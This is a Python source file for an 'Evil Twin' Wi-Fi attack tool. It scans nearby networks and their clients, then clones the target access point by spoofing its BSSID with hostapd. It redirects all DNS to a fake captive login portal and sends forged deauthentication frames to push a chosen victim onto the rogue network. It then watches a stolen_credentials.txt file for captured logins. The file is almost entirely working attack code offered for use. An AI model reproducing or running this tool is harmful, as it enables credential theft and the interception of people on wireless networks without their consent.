# evil_twin.py — Main attack tool for the Evil Twin attack.
#
# Attack flow:
#   Stage 1 — Scan the air for all nearby 802.11 networks (beacon sniffing)
#   Stage 2 — User selects the target network
#   Stage 3 — Scan for active clients on that network
#   Stage 4 — Bring up an identical rogue AP (Evil Twin) + captive portal
#   Stage 5 — Deauthenticate the chosen victim so they reconnect to our AP
#             and submit their credentials through the fake login page.

from scapy.all import *
import threading
import os
import time
import subprocess
import signal

# Suppress all Scapy internal output.
# Without this, Scapy prints \r progress characters that shift every subsequent
# print() call to the right on the terminal, making the output look misaligned.
conf.verb = 0

# --- Global state ---
portal_proc = None            # Popen handle for portal.py — killed on cleanup
networks    = {}              # bssid -> {SSID, Channel, Signal, Security}
clients     = set()           # MAC addresses of discovered clients on the target AP
stop_hopping = False          # flag that tells the channel-hopper thread to stop
stop_deauth  = threading.Event()  # set when the victim connects — stops the deauth loop


# ---------------------------------------------------------------------------
# Interface helpers
# ---------------------------------------------------------------------------

def list_wireless_interfaces():
    """Query 'iw dev' and return the names of all wireless interfaces.

    'iw dev' outputs a tree of physical devices and their logical interfaces.
    We parse every line that starts with 'Interface' to extract the name.
    """
    result = subprocess.run(["iw", "dev"], capture_output=True, text=True)
    ifaces = []
    for line in result.stdout.splitlines():
        line = line.strip()
        if line.startswith("Interface "):
            ifaces.append(line.split()[1])
    return ifaces

def select_interfaces():
    """Show all detected wireless interfaces and ask the user to assign two roles:
      - ATTACK interface: put into monitor mode for sniffing and deauth injection
      - AP interface:     used by hostapd to broadcast the Evil Twin network
    Two separate cards are required so one can sniff/deauth while the other broadcasts.
    """
    ifaces = list_wireless_interfaces()
    if len(ifaces) < 2:
        print(f"[!] At least 2 wireless interfaces are required. Found: {ifaces}")
        exit()

    print("\n--- Available Wireless Interfaces ---")
    for i, iface in enumerate(ifaces):
        print(f"  [{i}] {iface}")

    try:
        a  = int(input("\nSelect ATTACK interface (monitor + deauth): "))
        ap = int(input("Select AP interface (Evil Twin broadcast):   "))
        return ifaces[a], ifaces[ap]
    except (ValueError, IndexError):
        print("Invalid selection.")
        exit()

def setup_interfaces(attack_iface):
    """Prepare the system for packet injection and sniffing.

    1. Stop NetworkManager and wpa_supplicant — they fight over the interface
       and would put it back into managed mode while we work.
    2. Stop systemd-resolved — it listens on port 53 and would conflict with dnsmasq.
    3. Put the attack interface into monitor mode so it can receive ALL 802.11 frames,
       not just those addressed to our MAC (the default 'managed' behaviour).
    """
    print("[*] Setting up interfaces...")
    os.system("sudo systemctl stop NetworkManager > /dev/null 2>&1")
    os.system("sudo killall wpa_supplicant > /dev/null 2>&1")
    os.system("sudo systemctl stop systemd-resolved > /dev/null 2>&1")

    os.system(f"sudo ip link set {attack_iface} down > /dev/null 2>&1")
    os.system(f"sudo iw dev {attack_iface} set type monitor > /dev/null 2>&1")
    os.system(f"sudo ip link set {attack_iface} up > /dev/null 2>&1")


# ---------------------------------------------------------------------------
# Stage 1 — Network Discovery
# ---------------------------------------------------------------------------

def channel_hopper(attack_iface):
    """Continuously cycle through Wi-Fi channels 1–13.

    802.11 networks operate on specific channels (1–13 in the 2.4 GHz band).
    A network interface in monitor mode only captures frames on the channel it
    is currently tuned to. By hopping every 0.5 seconds we cover all channels
    within each 7-second window, so we do not miss networks on any channel
    during the 30-second discovery scan.
    """
    while not stop_hopping:
        for channel in range(1, 14):
            if stop_hopping:
                break
            os.system(f"iwconfig {attack_iface} channel {channel} > /dev/null 2>&1")
            time.sleep(0.5)

def get_channel(packet):
    """Parse the DS Parameter Set information element from a beacon frame.

    802.11 beacon frames carry a list of Information Elements (IEs).
    Each IE has an ID byte and a length+data field.
    IE ID 3 is the DS Parameter Set, which contains the AP's operating channel
    as a single byte. We walk the chain of Dot11Elt layers until we find it.
    """
    if packet.haslayer(Dot11Elt):
        p = packet[Dot11Elt]
        while isinstance(p, Dot11Elt):
            if p.ID == 3:
                try: return int(p.info[0])
                except: pass
            p = p.payload
    return None

def get_security(packet):
    """Determine the security type of a network from its beacon IEs.

    IE ID 48  → RSN (Robust Security Network) element → WPA2 or WPA3
    IE ID 221 with Microsoft OUI 00:50:F2:01 → WPA (the original, pre-802.11i)
    If neither IE is present but the Privacy capability bit (bit 4) is set
    in the beacon's capability field → WEP (old, deprecated encryption)
    Otherwise → Open (no encryption)
    """
    if packet.haslayer(Dot11Elt):
        p = packet[Dot11Elt]
        while isinstance(p, Dot11Elt):
            if p.ID == 48:
                return "WPA2"
            if p.ID == 221 and p.info[:4] == b'\x00\x50\xf2\x01':
                return "WPA"
            p = p.payload
    try:
        if packet[Dot11Beacon].cap & 0x0010:
            return "WEP"
    except Exception:
        pass
    return "Open"

def scan_handler(packet):
    """Callback called by Scapy's sniff() for every captured packet.

    We only care about Dot11Beacon frames — each beacon is a periodic
    announcement broadcast by an AP every ~100 ms.
    From the beacon we extract:
      - BSSID  (addr2 = transmitter address = AP MAC)
      - SSID   (first Dot11Elt, ID 0)
      - Channel (DS Parameter Set IE, ID 3)
      - RSSI   (signal strength from the RadioTap header added by the driver)
      - Security type (from RSN/WPA IEs and capability bits)
    We store each network once (keyed by BSSID) and print it immediately.
    """
    if packet.haslayer(Dot11Beacon):
        bssid = packet[Dot11].addr2
        if bssid not in networks:
            try: ssid = packet[Dot11Elt].info.decode('utf-8', errors='ignore')
            except: ssid = "<Error>"
            if not ssid or ssid == '\x00' * len(ssid): ssid = "<Hidden>"

            channel  = get_channel(packet)
            security = get_security(packet)
            # RadioTap is a pseudo-header prepended by the driver with rx metadata
            rssi = getattr(packet[RadioTap], 'dBm_AntSignal', 'N/A') if packet.haslayer(RadioTap) else 'N/A'

            networks[bssid] = {"SSID": ssid, "Channel": channel, "Signal": rssi, "Security": security}
            print(f"  {bssid} | {ssid:20s} | Ch:{str(channel):3s} | {str(rssi):4s} dBm | {security}")


# ---------------------------------------------------------------------------
# Stage 3 — Victim Identification
# ---------------------------------------------------------------------------

def client_handler(packet, target_bssid):
    """Identify devices that are actively communicating with the target AP.

    In 802.11, every data and management frame has three address fields:
      addr1 = receiver (destination)
      addr2 = transmitter (source)
      addr3 = BSSID (the AP)

    A client sending a frame TO the AP:  addr1=BSSID, addr2=client
    The AP sending a frame TO a client:  addr1=client, addr2=BSSID

    We check both directions and collect any non-broadcast MAC that appears
    as the 'other side' when the AP MAC is involved in the exchange.
    """
    if packet.haslayer(Dot11):
        addr1 = packet[Dot11].addr1
        addr2 = packet[Dot11].addr2

        for candidate in (addr2 if addr1 == target_bssid else None,
                          addr1 if addr2 == target_bssid else None):
            if candidate and candidate != "ff:ff:ff:ff:ff:ff" and candidate != target_bssid:
                if candidate not in clients:
                    clients.add(candidate)
                    print(f"  [*] Found client: {candidate}")


# ---------------------------------------------------------------------------
# Stage 4 — Evil Twin Creation
# ---------------------------------------------------------------------------

def monitor_hostapd(hostapd_proc, target_victim):
    """Watch hostapd's stdout for the victim's association event.

    When a client connects to an AP managed by hostapd, it prints a line:
        AP-STA-CONNECTED <client-mac>
    We scan every output line until we see both that keyword and the victim's
    MAC address. At that point the deauth loop is no longer needed (the victim
    is already on our AP), so we set the stop_deauth event to end it.
    """
    victim_mac = target_victim.lower()
    for line in hostapd_proc.stdout:
        line = line.strip()
        if "AP-STA-CONNECTED" in line and victim_mac in line.lower():
            print(f"\n[!!!] VICTIM CONNECTED TO EVIL TWIN ({target_victim})")
            print("[*] Captive portal is live — waiting for credentials...")
            stop_deauth.set()
            break

def monitor_credentials():
    """Poll stolen_credentials.txt for new entries and alert when credentials arrive.

    portal.py appends a line to stolen_credentials.txt every time the victim
    submits the fake login form. We track the last known file size and read
    only the new bytes since the last check, so we catch every submission
    without re-printing old ones. Runs in a daemon thread — exits with the
    main process.
    """
    cred_file = "stolen_credentials.txt"
    last_size = 0
    while True:
        try:
            if os.path.exists(cred_file):
                size = os.path.getsize(cred_file)
                if size > last_size:
                    with open(cred_file) as f:
                        f.seek(last_size)       # skip already-seen content
                        new_data = f.read()
                    last_size = size
                    if new_data.strip():
                        print("\n" + "=" * 50)
                        print("[!!!] CREDENTIALS CAPTURED — ATTACK SUCCESSFUL!")
                        print(new_data.strip())
                        print("=" * 50)
        except Exception:
            pass
        time.sleep(1)

def create_evil_twin(ssid, channel, target_bssid, ap_iface, target_victim):
    """Bring up the full Evil Twin infrastructure on the AP interface.

    Step-by-step:
      1. MAC spoofing via macchanger:
             The AP interface's hardware MAC is changed to match the legitimate AP's
             BSSID. This makes the Evil Twin indistinguishable at the MAC layer.
      2. hostapd.conf:
             Tells hostapd which interface to use, what SSID to broadcast, which
             channel to use, and which BSSID to advertise. The SSID and BSSID are
             copied exactly from the legitimate AP so clients auto-connect.
      3. dnsmasq.conf:
             Runs a DHCP server (gives the victim an IP) and a DNS server.
             The 'address=/#/192.168.1.1' line makes dnsmasq resolve EVERY domain
             to our IP, so every website the victim tries to visit reaches portal.py.
      4. hostapd — the AP daemon that broadcasts the fake network.
             Its stdout is captured into a pipe so monitor_hostapd() can read it.
      5. portal.py — Flask HTTP server serving the fake login page.
             Launched as a subprocess so everything runs under one tool.
      6. Two background threads:
             monitor_hostapd  — watches for victim association
             monitor_credentials — watches for captured credentials
    """
    print(f"\n[*] Setting up Evil Twin '{ssid}' | Ch:{channel} | BSSID:{target_bssid} | iface:{ap_iface}")

    # dnsmasq config: DHCP + wildcard DNS redirect to captive portal
    with open("dnsmasq.conf", "w") as f:
        f.write(f"interface={ap_iface}\n"
                f"dhcp-range=192.168.1.10,192.168.1.100,12h\n"
                f"dhcp-option=3,192.168.1.1\n"   # default gateway = us
                f"dhcp-option=6,192.168.1.1\n"   # DNS server = us
                f"address=/#/192.168.1.1\n")      # resolve every domain to our IP

    # hostapd config: broadcast an AP that looks identical to the real one
    with open("hostapd.conf", "w") as f:
        f.write(f"interface={ap_iface}\n"
                f"ssid={ssid}\n"
                f"hw_mode=g\n"
                f"channel={channel}\n"
                f"bssid={target_bssid}\n")

    # Kill any previous instances that might conflict
    os.system("sudo killall dnsmasq > /dev/null 2>&1")
    os.system("sudo killall hostapd > /dev/null 2>&1")

    # Bring the AP interface down before changing its MAC
    os.system(f"sudo ip link set {ap_iface} down > /dev/null 2>&1")

    # Spoof MAC: the AP interface will now advertise the same BSSID as the real AP
    os.system(f"sudo macchanger -m {target_bssid} {ap_iface} > /dev/null 2>&1")

    # Assign a static IP to the AP interface — this becomes the gateway and portal address
    os.system(f"sudo ip addr flush dev {ap_iface} > /dev/null 2>&1")
    os.system(f"sudo iw dev {ap_iface} set type managed > /dev/null 2>&1")
    os.system(f"sudo ip link set {ap_iface} up > /dev/null 2>&1")
    os.system(f"sudo ifconfig {ap_iface} 192.168.1.1 netmask 255.255.255.0 up > /dev/null 2>&1")

    # Start dnsmasq (DHCP + DNS). -d = don't daemonize (we manage its lifetime)
    subprocess.Popen(["sudo", "dnsmasq", "-C", "dnsmasq.conf", "-d"],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(1)   # give dnsmasq a moment to bind to the interface

    # Start hostapd and capture its stdout so we can detect client associations
    hostapd_proc = subprocess.Popen(["sudo", "hostapd", "hostapd.conf"],
                                     stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)

    # Launch the captive portal — part of this tool, no separate terminal needed
    portal_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "portal.py")
    global portal_proc
    portal_proc = subprocess.Popen(["sudo", "python3", portal_path],
                                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    time.sleep(1.5)
    os.system("stty sane")
    
    print("[+] Evil Twin is broadcasting!")
    print("[+] Captive portal running on 192.168.1.1:80")

    # daemon=True means these threads die automatically when the main process exits
    threading.Thread(target=monitor_hostapd, args=(hostapd_proc, target_victim), daemon=True).start()
    threading.Thread(target=monitor_credentials, daemon=True).start()


# ---------------------------------------------------------------------------
# Main flow
# ---------------------------------------------------------------------------

if __name__ == "__main__":

    # --- Interface setup ---
    ATTACK_IFACE, AP_IFACE = select_interfaces()
    setup_interfaces(ATTACK_IFACE)

    # --- Stage 1: Network Discovery ---
    # sniff() captures packets for 60 seconds; scan_handler() is called for each one.
    # The channel hopper thread runs in parallel to cover all channels.
    print(f"\n--- Stage 1: Network Discovery (60 sec) ---")
    hopper_thread = threading.Thread(target=channel_hopper, args=(ATTACK_IFACE,), daemon=True)
    hopper_thread.start()
    sniff(iface=ATTACK_IFACE, prn=scan_handler, timeout=60)
    stop_hopping = True
    signal.signal(signal.SIGINT, signal.default_int_handler)  # restore after scapy hijacks it

    network_list = list(networks.items())
    if not network_list:
        print("No networks found. Exiting.")
        exit()

    # --- Stage 2: Target Selection ---
    print("\n--- Stage 2: Select Target Network ---")
    for i, (bssid, data) in enumerate(network_list):
        print(f"  [{i}] {bssid} | {data['SSID']:20s} | Ch:{str(data['Channel']):3s} | {str(data['Signal']):4s} dBm | {data['Security']}")

    try:
        choice = int(input("\nSelect target network number: "))
        target_bssid, target_data = network_list[choice]
        target_channel = target_data['Channel']
    except (ValueError, IndexError):
        print("Invalid choice.")
        exit()

    # Lock the attack interface onto the target channel so we only see that network's traffic
    if target_channel:
        os.system(f"iwconfig {ATTACK_IFACE} channel {target_channel}")

    # --- Stage 3: Victim Identification ---
    # Sniff for 20 seconds on the target channel; client_handler() collects client MACs.
    print(f"\n--- Stage 3: Scanning for Clients on {target_bssid} (20 sec) ---")
    sniff(iface=ATTACK_IFACE, prn=lambda p: client_handler(p, target_bssid), timeout=20)
    signal.signal(signal.SIGINT, signal.default_int_handler)  # restore after scapy hijacks it

    client_list = list(clients)
    if not client_list:
        print("No active clients found.")
        exit()

    print("\n--- Select Victim ---")
    for i, mac in enumerate(client_list):
        print(f"  [{i}] {mac}")

    try:
        v_choice = int(input("\nSelect victim number: "))
        target_victim = client_list[v_choice]
    except (ValueError, IndexError):
        print("Invalid choice.")
        exit()

    # --- Stage 4: Evil Twin Creation ---
    create_evil_twin(target_data['SSID'], target_channel, target_bssid, AP_IFACE, target_victim)

    # --- Stage 5: Targeted Deauthentication ---
    # A Dot11Deauth frame tells the victim their session has ended.
    # We forge it to look like it came from the legitimate AP (addr2 = target_bssid).
    # Reason code 7: "Class 3 frame received from non-associated station" — a common,
    # benign-looking reason that most devices handle by immediately trying to reconnect.
    # We send in bursts of 10 and loop until stop_deauth is set by monitor_hostapd().
    print(f"\n--- Stage 5: Deauthing {target_victim} ---")
    print("Deauth stops automatically once the victim connects. Press Ctrl+C to abort.")

    dot11 = Dot11(addr1=target_victim, addr2=target_bssid, addr3=target_bssid)
    deauth_pkt = RadioTap()/dot11/Dot11Deauth(reason=7)

    try:
        while not stop_deauth.is_set():
            sendp(deauth_pkt, iface=ATTACK_IFACE, count=1, verbose=0)
            time.sleep(0.1)  # Python-level sleep — interrupted immediately by Ctrl+C

        print("\n[+] Deauth stopped — victim is on the Evil Twin.")
        print("[*] Monitoring for credentials. Press Ctrl+C to shut down.")
        while True:
            time.sleep(1)

    except KeyboardInterrupt:
        print("\n[*] Attack stopped by user. Cleaning up...")
        os.system("sudo killall dnsmasq hostapd > /dev/null 2>&1")
        if portal_proc is not None:
            portal_proc.kill()
        os.system("sudo systemctl start NetworkManager > /dev/null 2>&1")
        os.system("sudo systemctl start systemd-resolved > /dev/null 2>&1")
        print("[*] Cleanup done.")
